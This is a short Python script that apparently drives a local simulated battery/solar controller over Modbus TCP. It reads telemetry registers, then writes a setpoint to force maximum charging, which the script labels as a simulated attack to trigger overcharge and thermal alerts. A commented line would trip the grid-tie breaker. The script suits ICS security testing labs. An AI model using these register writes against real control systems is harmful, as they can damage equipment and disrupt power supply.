from pymodbus.client import ModbusTcpClient

client = ModbusTcpClient("127.0.0.1", port=5020)
client.connect()

# Read registers 40001-40005
rr = client.read_holding_registers(address=0, count=5, slave=1)
print("Current Telemetry [PV, SoC, Setpoint, Breaker, Temp]:", rr.registers)

# Simulate Attack: Force max +50kW charging (raw value 100) to trigger overcharge/thermal alert
client.write_register(address=2, value=100, slave=1)

# Simulate Attack: Trip the Grid-Tie Breaker (write 0 to register 40004)
# client.write_register(address=3, value=0, slave=1)

client.close()
